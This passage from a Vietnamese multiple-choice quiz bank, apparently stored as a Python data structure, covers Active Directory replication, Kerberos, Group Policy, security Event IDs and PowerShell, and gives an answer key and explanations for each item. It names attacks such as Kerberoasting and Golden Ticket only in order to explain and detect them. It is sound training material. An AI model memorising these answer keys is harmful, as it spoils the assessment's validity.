          'C': 'Thẻ thông minh cải thiện xác thực nhưng băm vẫn có thể xuất hiện trong bộ nhớ khi đăng nhập tương tác ở máy nhiễm. Việc vẫn đăng nhập vào mọi Tier là chính điều tier model muốn tránh.',
          'D': 'Gom máy vào một OU chỉ tiện gắn GPO và không liên quan tới tách đặc quyền. Ngược lại, nó xoá ranh giới giữa các Tier nên làm tăng rủi ro.'}),
        ('M3 · Sao chép AD · Phân tích',
         'Chạy `repadmin /showrepl` trên DC02, thấy kết quả dưới đây. Nguyên nhân và hành động đầu tiên hợp lý?\n\n```\nDC=example,DC=com\n    HN\\DC01 via RPC\n        Last attempt @ 2026-12-16 09:10:02 failed, result 8524 (0x214c):\n            The DSA operation is unable to proceed because of a DNS lookup failure.\n```',
         ['Lỗi tra cứu DNS; kiểm tra bản ghi CNAME GUID của DC01 và việc DC02 trỏ đúng DNS (`dcdiag /test:dns`)',
          'Schema Master bị mất vai trò; cần chiếm lại vai trò bằng `ntdsutil` trên DC02 rồi cho sao chép lại',
          'Tài khoản krbtgt hết hạn mật khẩu; cần đặt lại mật khẩu cho tài khoản này trên cả hai DC cùng lúc',
          'Chính sách mật khẩu domain quá chặt nên DC01 bị khoá; cần giảm độ dài tối thiểu trong GPO domain'],
         0,
         {'ok': 'Mã lỗi 8524 nghĩa là sao chép thất bại vì không tra cứu được DNS, thường do thiếu hoặc sai bản ghi CNAME dạng GUID của DC nguồn, hoặc DC đích dùng sai máy DNS. Bước đầu là `dcdiag /test:dns` và `nslookup` các bản ghi tương ứng.',
          'B': 'Mất Schema Master gây lỗi khi sửa schema chứ không phải lỗi DNS khi sao chép thông thường. Chiếm vai trò bằng `ntdsutil` là biện pháp cuối cùng và không liên quan mã 8524.',
          'C': 'krbtgt không có hạn dùng mật khẩu như tài khoản thường, và đổi mật khẩu không sửa được tra cứu DNS. Thông báo cũng không nhắc tới xác thực Kerberos.',
          'D': 'Chính sách mật khẩu không khoá DC. Máy DC xác thực với nhau bằng tài khoản máy có mật khẩu tự xoay, và thông báo chỉ rõ nguyên nhân là DNS.'}),
    ]),
    ('Mục 2 – Kerberos', [
        ('M3 · Pre-authentication · Nhận biết',
         '**Pre-authentication** trong bước AS-REQ của Kerberos có tác dụng gì?',
         ['Client chứng minh biết khoá của user bằng timestamp mã hoá trước khi KDC trả dữ liệu mã hoá',
          'Client gửi mật khẩu rõ qua kênh TLS để KDC so khớp với băm lưu trong cơ sở dữ liệu AD DS',
          'Dịch vụ đích xác nhận lại với KDC rằng service ticket của client vẫn còn thời hạn sử dụng',
          'KDC kiểm tra đồng hồ của client rồi tự đồng bộ giờ cho máy đó trước khi cấp vé gốc TGT'],
         0,
         {'ok': 'Với pre-auth, client gửi timestamp được mã hoá bằng khoá dẫn xuất từ mật khẩu; KDC giải mã được mới trả AS-REP. Nhờ vậy người lạ không thể xin dữ liệu mã hoá bằng khoá của user để bẻ khoá offline.',
          'B': 'Kerberos không gửi mật khẩu rõ; thứ gửi đi là dữ liệu mã hoá bằng khoá dẫn xuất từ mật khẩu. Do đó bước này không cần TLS để bảo vệ mật khẩu.',
          'C': 'Việc xác nhận vé dịch vụ thuộc về bước AP-REQ giữa client và dịch vụ, không phải pre-auth ở AS-REQ. Pre-auth xảy ra trước khi có bất kỳ vé nào.',
          'D': 'KDC không đồng bộ giờ cho client. Nó chỉ so timestamp với giờ của mình và từ chối nếu lệch quá ngưỡng (mặc định 5 phút), còn đồng bộ giờ là việc của dịch vụ thời gian Windows.'}),
        ('M3 · TGT và krbtgt · Nhận biết',
         'TGT do KDC cấp cho người dùng được mã hoá bằng khoá của tài khoản nào?',
         ['Tài khoản `krbtgt` của domain, nên chỉ KDC mới đọc và kiểm tra được nội dung TGT',
          'Tài khoản của chính người dùng, nên chỉ người dùng đó mới mở và đọc được nội dung TGT',
          'Tài khoản máy của DC đang phục vụ, nên mỗi DC có một TGT riêng không dùng được ở DC khác',
          'Tài khoản dịch vụ sở hữu SPN mà người dùng định truy cập, nên TGT chỉ dùng cho dịch vụ đó'],
         0,
         {'ok': 'TGT được niêm phong bằng khoá của `krbtgt`, tài khoản đặc biệt mà chỉ các KDC trong domain biết. Client giữ TGT nhưng không đọc/sửa được; đó cũng là lý do ai có băm krbtgt thì giả mạo được TGT (Golden Ticket).',
          'B': 'Khoá của người dùng dùng để mã hoá session key trả về cùng TGT trong AS-REP, không dùng niêm phong chính TGT. Nếu TGT mã hoá bằng khoá user thì KDC phải tra lại user ở mỗi lần dùng.',
          'C': 'Mọi DC trong domain dùng chung khoá krbtgt (được sao chép), nên TGT hợp lệ ở mọi DC của domain. Khoá không gắn với tài khoản máy của từng DC.',
          'D': 'Khoá của tài khoản dịch vụ niêm phong service ticket (TGS) chứ không phải TGT. TGT dùng để xin vé dịch vụ cho bất kỳ SPN nào, không giới hạn một dịch vụ.'}),
        ('M3 · Service ticket và SPN · Thông hiểu',
         'Vì sao bất kỳ người dùng domain nào cũng **xin được** service ticket của một SPN, kể cả khi họ không có quyền dùng dịch vụ đó?',
         ['KDC chỉ kiểm tra TGT hợp lệ rồi cấp vé; việc cho phép truy cập do chính dịch vụ quyết định sau đó',
          'KDC kiểm tra danh sách ACL của dịch vụ và luôn cấp vé khi người dùng thuộc nhóm Authenticated Users',
          'Vé dịch vụ chỉ là bản sao của TGT nên KDC không cần xem SPN mà client yêu cầu ở bước TGS-REQ',
          'Dịch vụ tự gửi vé tới client trước, KDC chỉ xác nhận chữ ký sau khi client đã nhận vé thành công'],
         0,
         {'ok': 'Kerberos tách xác thực và phân quyền: KDC chỉ xác thực (TGT hợp lệ) và cấp vé mã hoá bằng khoá của tài khoản dịch vụ. Dịch vụ đọc PAC trong vé rồi tự quyết định cho vào hay không. Đây là điều kiện cho Kerberoasting.',
          'B': 'KDC không đọc ACL của dịch vụ để cấp vé; quyết định truy cập nằm ở dịch vụ. Nếu KDC từ chối theo ACL thì Kerberoasting đã không khả thi.',
          'C': 'Service ticket là vé khác, mã hoá bằng khoá của tài khoản sở hữu SPN, và KDC dùng SPN trong TGS-REQ để chọn khoá. Nó không phải bản sao của TGT.',
          'D': 'Dòng chảy luôn bắt đầu từ client: client xin vé từ KDC rồi mang tới dịch vụ ở bước AP-REQ. Dịch vụ không phát vé trước cho client.'}),
        ('M3 · Kerberos và NTLM · Thông hiểu',
         'Người dùng truy cập `\\\\192.168.1.20\\data` (bằng địa chỉ IP) thay vì `\\\\fs01.example.com\\data`. Vì sao thường dẫn đến NTLM?',
         ['Địa chỉ IP không khớp SPN nào đã đăng ký, nên client không xin được vé Kerberos và lùi về NTLM',
          'Giao thức SMB không hỗ trợ Kerberos, nên mọi truy cập thư mục chia sẻ đều phải dùng NTLM',
          'KDC chỉ cấp vé cho tên NetBIOS ngắn, nên tên miền đầy đủ lẫn địa chỉ IP đều bị KDC từ chối',
          'Windows tự tắt Kerberos khi máy chủ nằm cùng mạng LAN với client để giảm độ trễ xác thực'],
         0,
         {'ok': 'Kerberos cần một SPN như `cifs/fs01.example.com` để biết cấp vé cho tài khoản nào. Địa chỉ IP không có SPN, nên client lùi về NTLM (không xác thực hai chiều, dễ bị relay). Vì vậy nên truy cập bằng FQDN.',
          'B': 'SMB hỗ trợ Kerberos tốt; truy cập bằng tên máy cho ra service ticket `cifs/...`. Chỉ khi dùng IP hoặc thiếu SPN mới lùi về NTLM.',
          'C': 'KDC cấp vé theo SPN, trong đó có dạng FQDN đầy đủ. Không có quy tắc chỉ nhận tên NetBIOS ngắn.',
          'D': 'Vị trí mạng không ảnh hưởng lựa chọn giao thức. Windows ưu tiên Kerberos nếu xin được vé, bất kể client và máy chủ có cùng LAN hay không.'}),
        ('M3 · Lệch giờ Kerberos · Vận dụng',
         'Máy chủ thành viên báo `KRB_AP_ERR_SKEW` khi người dùng đăng nhập; đồng hồ máy chủ này chậm 8 phút so với DC. Cách khắc phục đúng và bền vững?',
         ['Đồng bộ giờ theo chuỗi domain bằng `w32tm /resync`, giữ PDC Emulator lấy giờ từ nguồn NTP tin cậy',
          'Tăng giá trị "Maximum tolerance for computer clock synchronization" lên 60 phút trong Default Domain Policy',
          'Tắt pre-authentication của người dùng để KDC không còn kiểm tra timestamp trong AS-REQ nữa',
          'Chuyển người dùng sang đăng nhập bằng NTLM bằng cách chặn cổng `88` trên tường lửa của máy chủ'],
         0,
         {'ok': 'Dung sai mặc định của Kerberos là 5 phút; lệch 8 phút bị từ chối. Cách bền vững là đồng bộ giờ qua dịch vụ Windows Time: máy thành viên lấy giờ từ DC, DC lấy từ PDC Emulator của forest, PDC Emulator lấy từ NTP tin cậy. Dùng `w32tm /resync` để ép đồng bộ.',
          'B': 'Có thể nới dung sai, nhưng 60 phút làm yếu khả năng chống phát lại vé và che giấu sự cố đồng hồ. Cách chuẩn vẫn là sửa nguồn giờ.',
          'C': 'Tắt pre-authentication làm tăng nguy cơ AS-REP Roasting và không giải quyết lệch giờ với dịch vụ. Lỗi vẫn xuất hiện ở bước xác thực với máy chủ.',
          'D': 'Chặn cổng `88` buộc dùng NTLM yếu hơn, đồng thời bỏ lợi ích Kerberos. Đó là hạ cấp bảo mật chứ không phải sửa lỗi đồng hồ.'}),
        ('M3 · Phân tích vé Kerberos · Phân tích',
         'Sau khi truy cập `\\\\192.168.1.20\\data`, chạy `klist` trên máy trạm thấy kết quả dưới đây. Kết luận hợp lý nhất?\n\n```\nCached Tickets: (1)\n#0>  Client: an @ EXAMPLE.COM\n     Server: krbtgt/EXAMPLE.COM @ EXAMPLE.COM\n     KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96\n```',
         ['Người dùng có TGT nhưng không có vé `cifs/...`, nên phiên SMB này đã xác thực bằng NTLM (do dùng IP)',
          'Truy cập thất bại hoàn toàn vì thiếu service ticket, nên người dùng không mở được thư mục chia sẻ',
          'KDC từ chối cấp vé dịch vụ vì AES-256 bị tắt, cần bật RC4 trong chính sách để cấp vé cho `cifs`',
          'TGT đã bị đánh cắp và dùng lại ở máy khác, vì danh sách vé chỉ có đúng một vé là `krbtgt`'],
         0,
         {'ok': 'Danh sách chỉ có TGT, không có vé `cifs/...` dù người dùng đã mở được thư mục. Điều đó cho thấy xác thực không dùng Kerberos: truy cập bằng IP không có SPN nên lùi về NTLM; có thể kiểm tra bằng sự kiện 4624 với gói xác thực NTLM.',
          'B': 'Dữ liệu không nói truy cập thất bại; đề bài chỉ nói người dùng đã truy cập thư mục. Thiếu vé `cifs` chỉ chứng tỏ không dùng Kerberos cho phiên đó.',
          'C': 'KDC không từ chối vì AES-256: TGT đang dùng đúng AES-256. Không có vé `cifs` là do client không xin được vé cho tên là địa chỉ IP, không phải vì kiểu mã hoá.',
          'D': 'Chỉ có một TGT trong bộ nhớ là bình thường trước khi dùng dịch vụ Kerberos nào. Không có dấu hiệu đánh cắp nếu chưa có thêm sự kiện lạ trên DC.'}),
    ]),
    ('Mục 3 – Group Policy (GPO)', [
        ('M3 · Thứ tự LSDOU · Nhận biết',
         'Thứ tự áp dụng GPO mặc định là gì, và khi hai GPO xung đột cùng một cài đặt thì GPO nào có hiệu lực?',
         ['Local, Site, Domain, OU; GPO áp dụng sau (gần đối tượng nhất) ghi đè GPO áp dụng trước',
          'Domain, Site, Local, OU; GPO áp dụng trước (ở cấp cao nhất) luôn thắng GPO áp dụng sau',
          'OU, Domain, Site, Local; GPO ở OU thắng vì nó được máy trạm đọc từ DC đầu tiên',
          'Site, Local, OU, Domain; GPO nào có tên theo thứ tự chữ cái đứng trước thì sẽ thắng'],
         0,
         {'ok': 'Thứ tự LSDOU: Local, Site, Domain, rồi OU (OU lồng thì từ ngoài vào trong). GPO áp dụng sau ghi đè GPO trước khi cùng cài đặt, nên GPO gắn ở OU gần máy nhất thường thắng, trừ khi cấp trên đặt Enforced.',
          'B': 'Đảo ngược thứ tự và quy tắc thắng. Local luôn đi trước, và GPO áp dụng sau mới thắng, không phải GPO cấp cao nhất.',
          'C': 'OU được áp sau cùng chứ không đầu tiên, và việc thắng không phụ thuộc thời điểm máy đọc từ DC. Máy trạm áp theo thứ tự quy định của chính sách.',
          'D': 'Tên GPO không quyết định ưu tiên. Thứ tự link trong cùng một cấp mới quyết định, GPO có link order nhỏ hơn (số 1) được áp sau và thắng.'}),
        ('M3 · Windows LAPS · Nhận biết',
         'Mục đích chính của **Windows LAPS** là gì?',
         ['Đặt mật khẩu quản trị cục bộ duy nhất cho từng máy, lưu trong AD và tự xoay định kỳ',
          'Tự sinh mật khẩu 240 ký tự cho tài khoản dịch vụ chạy dịch vụ chung trên nhiều máy chủ',
          'Chặn người dùng thường chạy tệp thực thi không có chữ ký số trong thư mục tải về',
          'Mã hoá toàn bộ ổ đĩa của máy trạm và lưu khoá khôi phục BitLocker vào đối tượng máy'],
         0,
         {'ok': 'LAPS mỗi máy một mật khẩu quản trị cục bộ ngẫu nhiên, lưu trong AD (có phân quyền đọc) hoặc Entra, và tự đổi theo lịch. Mật khẩu duy nhất từng máy chặn di chuyển ngang kiểu Pass-the-Hash bằng một tài khoản quản trị cục bộ chung.',
          'B': 'Mật khẩu 240 ký tự cho tài khoản dịch vụ là chức năng của gMSA. LAPS xử lý tài khoản quản trị cục bộ chứ không phải tài khoản dịch vụ domain.',
          'C': 'Chặn tệp thực thi không ký thuộc về AppLocker hoặc WDAC. LAPS không kiểm soát việc chạy ứng dụng.',
          'D': 'Mã hoá ổ đĩa và lưu khoá khôi phục là việc của BitLocker. Hai tính năng cùng lưu bí mật trong AD nhưng bảo vệ đối tượng khác nhau.'}),
        ('M3 · Enforced và Block Inheritance · Thông hiểu',
         'OU `Workstations` bật **Block Inheritance**. GPO `Security Baseline` gắn ở domain được đặt **Enforced**. Điều gì xảy ra với máy trong OU đó?',
         ['`Security Baseline` vẫn áp dụng vì Enforced vượt qua Block Inheritance của OU',
          '`Security Baseline` bị chặn vì Block Inheritance luôn thắng mọi GPO ở cấp trên',
          '`Security Baseline` chỉ áp dụng cho tài khoản người dùng, còn máy tính thì bị chặn',
          '`Security Baseline` bị huỷ liên kết ở domain, mọi máy khác trong domain cũng mất nó'],
         0,
         {'ok': 'GPO Enforced (No Override) không bị Block Inheritance chặn và không bị GPO cấp thấp ghi đè cùng cài đặt. Đây là cách ban quản trị domain bảo đảm đường cơ sở bảo mật vẫn được áp dụng.',
          'B': 'Block Inheritance chỉ chặn các GPO không Enforced. Ngược lại nó không chặn được GPO Enforced.',
          'C': 'Enforced áp dụng cho cả phần cấu hình máy tính và người dùng của GPO. Không có quy tắc chỉ áp phần người dùng.',
          'D': 'Block Inheritance chỉ tác động tới OU đặt cờ, không huỷ liên kết GPO ở domain. Máy ngoài OU đó vẫn nhận GPO bình thường.'}),
        ('M3 · Chính sách mật khẩu và FGPP · Thông hiểu',
         'Vì sao đặt chính sách độ dài mật khẩu trong một GPO gắn vào OU `IT` **không** làm đổi yêu cầu mật khẩu của tài khoản domain trong OU đó, và nên dùng gì?',
         ['Chính sách tài khoản domain chỉ có hiệu lực ở cấp domain; dùng Fine-Grained Password Policy cho nhóm riêng',
          'GPO gắn ở OU không được phép chứa mục Password Policy; phải dùng Local Security Policy trên từng DC',
          'Mật khẩu của người dùng domain do Kerberos quản lý, GPO không có quyền can thiệp vào mật khẩu',
          'Cài đặt chỉ có hiệu lực sau khi khởi động lại cả forest; nên dùng Default Domain Controllers Policy'],
         0,
         {'ok': 'Với tài khoản domain, chính sách mật khẩu, khoá tài khoản và Kerberos chỉ được DC lấy từ GPO ở cấp domain (Default Domain Policy). GPO ở OU chỉ ảnh hưởng tài khoản cục bộ của máy. Muốn nhóm đặc biệt (như quản trị viên) mật khẩu dài hơn thì dùng PSO của Fine-Grained Password Policy.',
          'B': 'GPO ở OU vẫn chứa được mục Password Policy nhưng nó chỉ tác động lên tài khoản cục bộ trên máy thuộc OU. Không cần sửa trực tiếp từng DC.',
          'C': 'Kerberos xác thực chứ không đặt quy tắc mật khẩu. Quy tắc nằm ở chính sách tài khoản của domain mà DC áp dụng khi đổi mật khẩu.',
          'D': 'Không cần khởi động lại forest. Default Domain Controllers Policy gắn vào OU của DC nên không đổi chính sách của tài khoản domain.'}),
        ('M3 · Security filtering · Vận dụng',
         'Cần chính sách chặn ghi vào ổ USB (cấu hình **máy tính**) chỉ áp cho nhóm máy `Laptops-Sales`. Cách cấu hình đúng?',
         ['Trong Security Filtering bỏ Authenticated Users, thêm nhóm máy `Laptops-Sales` với quyền Read và Apply',
          'Thêm nhóm người dùng `Sales` vào Security Filtering vì chính sách máy tính chạy theo tài khoản người dùng',
          'Tạo WMI filter kiểm tra tên người dùng đang đăng nhập rồi gắn GPO vào gốc domain cho mọi máy',
          'Đặt GPO ở chế độ Enforced tại gốc domain, sau đó tắt phần User Configuration cho nhóm Sales'],
         0,
         {'ok': 'Security filtering quyết định đối tượng nhận GPO. Cấu hình máy tính chỉ áp khi tài khoản máy có quyền Read và Apply group policy, nên nhóm lọc phải chứa tài khoản máy `Laptops-Sales`; bỏ Authenticated Users để loại các máy khác.',
          'B': 'Cấu hình máy tính áp dụng cho tài khoản máy chứ không phải người dùng. Nhóm người dùng `Sales` không chứa tài khoản máy nên GPO sẽ không áp.',
          'C': 'WMI filter lọc theo thuộc tính của máy (ví dụ phiên bản hệ điều hành), không lọc theo người dùng đăng nhập. Gắn ở gốc domain vẫn dễ áp nhầm máy khác.',
          'D': 'Enforced chỉ buộc GPO không bị ghi đè hoặc chặn, nó làm GPO áp rộng hơn chứ không thu hẹp. Tắt User Configuration cũng không làm thay đổi đối tượng nhận cấu hình máy tính.'}),
        ('M3 · Phân tích gpresult · Phân tích',
         'GPO `Block USB` chặn ghi USB được áp cho nhóm `Sales-Users` (nhóm **người dùng**), nhưng USB vẫn ghi được. `gpresult /r /scope computer` cho kết quả dưới đây. Nguyên nhân và cách sửa?\n\n```\nThe following GPOs were not applied because they were filtered out\n    Block USB\n        Filtering:  Denied (Security)\n```',
         ['Tài khoản máy không nằm trong nhóm lọc; thêm nhóm máy vào Security Filtering hoặc chuyển chính sách sang User Configuration',
          'GPO bị Block Inheritance chặn ở OU; cần bật Enforced hoặc xoá Block Inheritance trên OU `Workstations`',
          'Máy chưa làm tươi chính sách; chỉ cần đợi 90 phút hoặc khởi động lại để GPO tự được áp dụng',
          'WMI filter đánh giá sai phiên bản hệ điều hành; cần sửa truy vấn WMI để khớp với Windows 11'],
         0,
         {'ok': 'Dòng `Denied (Security)` cho biết GPO bị loại vì security filtering: tài khoản máy không thuộc nhóm có quyền Apply. Cấu hình máy tính cần đối tượng lọc là máy; hoặc dùng cài đặt User Configuration nếu muốn lọc theo nhóm người dùng.',
          'B': 'Nếu do Block Inheritance thì GPO sẽ không xuất hiện trong danh sách hoặc ghi chú khác. Dòng lọc nêu rõ `Denied (Security)` nên nguyên nhân là quyền Apply.',
          'C': 'Chờ làm tươi chỉ giải quyết GPO chưa tải về. Ở đây kết quả đã nêu lý do bị lọc, nên có chờ cũng không đổi.',
          'D': 'WMI filter sẽ hiện `Denied (WMI Filter)` chứ không phải `Denied (Security)`. Chuỗi trong kết quả chỉ ra nguồn lọc là bảo mật.'}),
    ]),
    ('Mục 4 – Event Viewer và Event ID bảo mật', [
        ('M3 · Khoá tài khoản · Nhận biết',
         'Sự kiện Security nào trên DC ghi nhận một tài khoản người dùng **bị khoá (lockout)** và cho biết máy gây khoá?',
         ['`4740`, có trường Caller Computer Name chỉ ra máy phát sinh các lần nhập sai',
          '`4720`, có trường Target Account cho biết ai là người vừa được tạo tài khoản mới',
          '`4672`, có trường Privileges liệt kê các đặc quyền đặc biệt của phiên đăng nhập',
          '`1102`, có trường Subject cho biết ai đã xoá nhật ký Security trên máy chủ này'],
         0,
         {'ok': '`4740` được ghi trên DC khi tài khoản bị khoá và chứa Caller Computer Name, đó là điểm đầu mối để dò máy hoặc dịch vụ đang nhập sai mật khẩu. Kết hợp `4625` hoặc `4771` trên nguồn để truy ra tiến trình lỗi.',
          'B': '`4720` ghi việc tạo tài khoản người dùng mới. Sự kiện này quan trọng khi kẻ tấn công tạo tài khoản bền vững, nhưng không liên quan tới khoá tài khoản.',
          'C': '`4672` xuất hiện khi phiên đăng nhập được cấp đặc quyền nhạy cảm (như SeDebugPrivilege) và hay đi cùng đăng nhập quản trị. Nó không báo khoá tài khoản.',
          'D': '`1102` ghi việc nhật ký Security bị xoá, thường là dấu hiệu xoá dấu vết. Nó cũng không có thông tin về lockout.'}),
        ('M3 · Xoá nhật ký · Nhận biết',
         'Kẻ tấn công xoá nhật ký để che dấu vết. Sự kiện nào cho biết nhật ký **Security** đã bị xoá?',
         ['`1102` trong nhật ký Security, ghi lại tài khoản thực hiện thao tác xoá',
          '`7045` trong nhật ký System, ghi lại việc một dịch vụ mới được cài đặt',
          '`4104` trong nhật ký PowerShell, ghi lại nội dung một script block đã chạy',
          '`4776` trong nhật ký Security của DC, ghi lại một lần kiểm tra thông tin NTLM'],
         0,
         {'ok': '`1102` được ghi như sự kiện cuối cùng trong nhật ký Security vừa bị xoá (nhật ký System là `104`). Nó nêu tài khoản đã xoá, nên phải đẩy nhật ký sang máy thu (WEF/SIEM) để kẻ xâm nhập không xoá mất bằng chứng.',
          'B': '`7045` báo cài dịch vụ mới (hay thấy khi công cụ di chuyển ngang tạo dịch vụ tạm). Nó không nói gì về việc xoá nhật ký.',
          'C': '`4104` lưu mã PowerShell thực thi nhờ script block logging, hữu ích điều tra lệnh độc hại. Nó không báo việc xoá nhật ký.',
          'D': '`4776` ghi DC kiểm tra thông tin xác thực NTLM của một tài khoản, hữu ích phát hiện đăng nhập NTLM. Nó không liên quan tới xoá nhật ký.'}),
        ('M3 · Logon Type · Thông hiểu',
         'Trong sự kiện `4624`, phân biệt đúng giữa các **Logon Type**?',
         ['Type 2 là đăng nhập tại chỗ, Type 3 qua mạng (như SMB), Type 10 qua Remote Desktop',
          'Type 2 là đăng nhập qua mạng, Type 3 tại chỗ, Type 10 là tác vụ chạy theo lịch (batch)',
          'Type 2 là Remote Desktop, Type 3 là mở khoá màn hình, Type 10 là đăng nhập tại chỗ',
          'Type 2 là dịch vụ chạy nền, Type 3 là đăng nhập đệm, Type 10 là truy cập qua mạng'],
         0,
         {'ok': 'Type 2 là Interactive (gõ phím tại máy), Type 3 là Network (truy cập thư mục chia sẻ, SMB), Type 10 là RemoteInteractive (RDP). Ngoài ra Type 4 là batch, 5 là service, 7 là unlock, 11 là cached.',
          'B': 'Đảo nghĩa: Type 3 mới là qua mạng, còn Type 4 mới là batch. Nhầm lẫn này làm đọc sai nguồn truy cập khi điều tra.',
          'C': 'Remote Desktop là Type 10, mở khoá màn hình là Type 7. Hai Type này bị xáo trộn nên không đúng.',
          'D': 'Dịch vụ là Type 5, cached là Type 11, và truy cập mạng là Type 3. Cách ghép trong phương án này sai cả ba.'}),
        ('M3 · Nhóm bảo mật 4728 và 4732 · Thông hiểu',
         'Giám sát phát hiện sự kiện `4728` rồi `4732` liên tiếp ngay sau `4720`. Chúng cùng gợi ý điều gì?',
         ['Một tài khoản mới được tạo rồi được thêm vào nhóm bảo mật toàn cục và nhóm cục bộ',
          'Tài khoản vừa bị khoá và hệ thống chuyển nó sang nhóm Protected Users để tạm cách ly',
          'Một GPO vừa được áp dụng lại và máy trạm tự đưa tài khoản vào nhóm theo cài đặt chính sách',
          'Tài khoản dịch vụ vừa đổi mật khẩu và AD tự thêm nó vào nhóm quản trị của máy chủ ứng dụng'],
         0,
         {'ok': '`4720` là tạo tài khoản; `4728` là thêm thành viên vào nhóm bảo mật toàn cục (global) và `4732` vào nhóm cục bộ. Chuỗi này là dấu hiệu kẻ tấn công tạo tài khoản bền vững và cấp quyền, nhất là khi nhóm là Domain Admins hoặc Administrators.',
          'B': 'Khoá tài khoản sinh `4740`, và AD không tự chuyển tài khoản vào Protected Users. Chuỗi trong câu hỏi mô tả tạo tài khoản và thêm nhóm.',
          'C': 'GPO không tự thêm tài khoản vào nhóm bảo mật của domain; GPO có thể đặt Restricted Groups, nhưng khi đó nguồn thay đổi khác với chuỗi tạo tài khoản. Hơn nữa `4720` đã cho thấy tài khoản được tạo.',
          'D': 'Đổi mật khẩu sinh `4723/4724`, và AD không tự thêm tài khoản vào nhóm quản trị. Chuỗi này không trùng với đổi mật khẩu.'}),
        ('M3 · Get-WinEvent lọc nhật ký · Vận dụng',
         'Cần liệt kê sự kiện khoá tài khoản (`4740`) trong **24 giờ gần nhất** trên DC bằng PowerShell, lọc hiệu quả ngay ở nguồn. Lệnh phù hợp?',
         ['`Get-WinEvent -FilterHashtable @{LogName="Security"; Id=4740; StartTime=(Get-Date).AddHours(-24)}`',
          '`Get-EventLog -LogName Security | Where-Object { $_.Id -eq 4740 } | Select-Object -Last 24`',
          '`Get-WinEvent -LogName Security | Where-Object { $_.Message -like "*4740*" -and $_.Id -gt 24 }`',
          '`Get-ADUser -Filter "LockedOut -eq $true" -Properties LockedOut | Get-WinEvent -Id 4740`'],
         0,
         {'ok': '`-FilterHashtable` đẩy điều kiện LogName, Id, StartTime xuống nguồn nhật ký nên nhanh hơn nhiều so với đọc hết rồi lọc. Đây là cách khuyến nghị cho nhật ký Security lớn.',
          'B': '`Select-Object -Last 24` lấy 24 sự kiện cuối chứ không phải 24 giờ, và `Get-EventLog` đọc toàn bộ nhật ký trước khi lọc nên chậm. Phương án này cũng sai ý thời gian.',
          'C': 'Lọc bằng chuỗi trong Message dễ bắt nhầm, và điều kiện `$_.Id -gt 24` vô nghĩa. Đồng thời lệnh đọc hết nhật ký rồi mới lọc nên không hiệu quả.',
          'D': '`Get-ADUser` trả về đối tượng người dùng chứ không phải dữ liệu để đưa vào `Get-WinEvent`; cú pháp này không lọc sự kiện theo người dùng bị khoá.'}),
        ('M3 · Điều tra RDP brute force · Phân tích',
         'Trích nhật ký Security trên máy chủ `SRV01` (tóm tắt). Kết luận và hành động ưu tiên?\n\n```\n09:12:01 4625 Type=10 Account=Administrator Src=198.51.100.7 Status=0xC000006A\n09:12:03 4625 Type=10 Account=Administrator Src=198.51.100.7 Status=0xC000006A\n  ... (180 sự kiện tương tự)\n09:19:44 4624 Type=10 Account=Administrator Src=198.51.100.7\n09:19:45 4672 Account=Administrator\n09:21:10 4720 Account=svc-backup2 (tạo mới)\n09:21:12 4732 Account=svc-backup2 -> Administrators\n```',
         ['Dò mật khẩu RDP thành công rồi tạo tài khoản quản trị; cô lập máy, đổi mật khẩu và rà soát tài khoản mới',
          'Người dùng quên mật khẩu rồi nhập đúng; chỉ cần ghi nhận và hướng dẫn họ đặt lại mật khẩu cho dễ nhớ',
          'Tấn công Kerberoasting đang diễn ra; cần đổi mật khẩu tài khoản dịch vụ và chuyển sang AES-only',
          'Đây là lỗi đồng bộ giờ giữa máy chủ và DC; cần chạy `w32tm /resync` rồi theo dõi thêm 24 giờ'],
         0,
         {'ok': 'Hàng trăm lần `4625` (Type 10, status `0xC000006A` là sai mật khẩu) từ cùng nguồn, rồi `4624` thành công, `4672` đặc quyền, sau đó tạo tài khoản `4720` và thêm vào Administrators `4732` cho thấy brute force RDP đã thành công. Cần cô lập, đổi mật khẩu, xoá tài khoản lạ, và hạn chế RDP (VPN, NLA, MFA).',
          'B': 'Người dùng thật không thể gây hơn 180 lần sai trong vài phút từ một địa chỉ ngoài. Việc tạo tài khoản mới và thêm vào Administrators còn cho thấy hành vi duy trì quyền truy cập.',
          'C': 'Kerberoasting sinh sự kiện `4769` trên DC, không sinh `4625` Type 10 trên máy chủ RDP. Mẫu log ở đây là dò mật khẩu RDP.',
          'D': 'Lệch giờ gây lỗi Kerberos chứ không tạo hàng trăm lần sai mật khẩu và đăng nhập thành công sau đó. Phản ứng này bỏ qua tài khoản quản trị lạ vừa xuất hiện.'}),
    ]),
    ('Mục 5 – PowerShell quản trị và điều tra', [
        ('M3 · Cmdlet AD · Nhận biết',
         'Cmdlet nào liệt kê thành viên của nhóm `Domain Admins`, kể cả thành viên thuộc nhóm lồng bên trong?',
         ['`Get-ADGroupMember -Identity "Domain Admins" -Recursive`',
          '`Get-ADUser -Identity "Domain Admins" -Properties MemberOf`',
          '`Get-ADComputer -Filter * -SearchBase "CN=Domain Admins"`',
          '`Get-LocalUser -Name "Domain Admins" | Get-LocalGroupMember`'],
         0,
         {'ok': '`Get-ADGroupMember` lấy thành viên của nhóm AD, thêm `-Recursive` để mở rộng cả nhóm lồng nhau. Cần chạy định kỳ để phát hiện thành viên lạ trong nhóm đặc quyền.',
          'B': '`Get-ADUser` làm việc với tài khoản người dùng chứ không phải nhóm, và `MemberOf` cho biết người dùng thuộc nhóm nào, tức chiều ngược lại.',
          'C': '`Get-ADComputer` liệt kê đối tượng máy tính, không phải thành viên nhóm. `-SearchBase` cũng phải là một đường dẫn DN của container hợp lệ.',
          'D': '`Get-LocalUser` chỉ xem tài khoản cục bộ trên máy hiện tại và không biết nhóm domain. Nhóm `Domain Admins` do AD quản lý.'}),
        ('M3 · Script block logging · Nhận biết',
         'Tính năng **PowerShell script block logging** ghi sự kiện nào, và có ích gì khi điều tra?',
         ['Sự kiện `4104` ghi nội dung mã PowerShell thực thi, kể cả mã đã được giải mã từ dạng làm rối',
          'Sự kiện `4624` ghi mỗi phiên đăng nhập PowerShell từ xa cùng địa chỉ IP của máy khởi chạy',
          'Sự kiện `7045` ghi việc cài dịch vụ PowerShell mới cùng tên tệp thực thi của dịch vụ',
          'Sự kiện `4688` ghi mọi lệnh con được gõ vào cửa sổ PowerShell kèm đối số của từng lệnh'],
         0,
         {'ok': '`4104` trong `Microsoft-Windows-PowerShell/Operational` lưu văn bản script block mà engine thực thi, thường là dạng đã giải mã, nên lộ rõ lệnh tải về hoặc mã độc bị làm rối. Bật bằng GPO "Turn on PowerShell Script Block Logging".',
